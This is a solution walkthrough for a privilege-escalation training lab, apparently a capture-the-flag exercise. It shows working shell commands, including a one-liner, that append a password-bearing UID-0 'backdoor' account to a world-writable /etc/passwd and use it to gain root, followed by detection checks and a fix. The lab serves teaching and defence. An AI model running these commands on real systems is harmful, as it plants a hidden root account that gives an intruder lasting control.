# Lab 08 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
# 1. Confirm /etc/passwd is writable
ls -l /etc/passwd          # -rw-r--rw-  (world-writable)

# 2. Generate a known password hash
openssl passwd -6 'LabPass123'
# $6$abc...$def...        (copy this)

# 3. Append a UID-0 account. Fields: name:hash:uid:gid:comment:home:shell
echo 'rootx:<PASTE_HASH>:0:0:backdoor:/root:/bin/bash' >> /etc/passwd

# 4. Become that user (it IS root: uid 0)
su rootx                   # password: LabPass123
id                         # uid=0(root)
cat /opt/lab/08-writable-passwd/flag.txt
# RUCR{writable_etc_passwd_add_root}
```

One-liner for the hash + append:
```bash
printf 'rootx:%s:0:0:backdoor:/root:/bin/bash\n' "$(openssl passwd -6 'LabPass123')" >> /etc/passwd
```

## Why it works

The second field of an `/etc/passwd` line can hold a crypt hash directly (not
just the `x` placeholder). Login/`su` will validate against it. By setting UID
and GID to `0`, the new account *is* root — same UID as root, so the kernel
grants it root's privileges.

## Detection

- File-integrity monitoring on `/etc/passwd` catches the appended line.
- A check for multiple UID-0 accounts flags the backdoor:
  `awk -F: '$3==0{print $1}' /etc/passwd`.
- `auditd` with `-w /etc/passwd -p wa` records the write.

## Fix

```bash
sudo chmod 0644 /etc/passwd
# remove the rogue line:
sudo sed -i '/^rootx:/d' /etc/passwd
```
(The lab reset script restores `/etc/passwd` to `0644`.)
